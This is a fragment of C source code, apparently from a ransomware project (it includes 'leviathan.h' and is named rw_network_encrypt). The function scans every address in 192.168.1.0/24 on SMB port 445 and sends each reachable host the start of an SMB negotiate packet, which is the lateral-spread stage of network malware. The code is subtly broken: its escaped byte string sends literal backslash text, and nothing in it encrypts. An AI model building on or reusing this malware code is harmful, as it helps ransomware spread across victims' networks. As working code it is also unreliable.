#include "../include/leviathan.h"
void rw_network_encrypt(u8*k,u32 kl){for(int i=1;i<255;i++){char ip[16];snprintf(ip,16,"192.168.1.%d",i);SOCKET s=socket(AF_INET,SOCK_STREAM,0);struct sockaddr_in a={AF_INET,htons(445)};a.sin_addr.s_addr=inet_addr(ip);if(connect(s,(struct sockaddr*)&a,sizeof(a))==0){send(s,"\\x00\\x00\\x00\\xa4\\xffSMBr\\x00\\x00\\x00\\x00\\x18\\x53\\xc8",18,0);}closesocket(s);}}
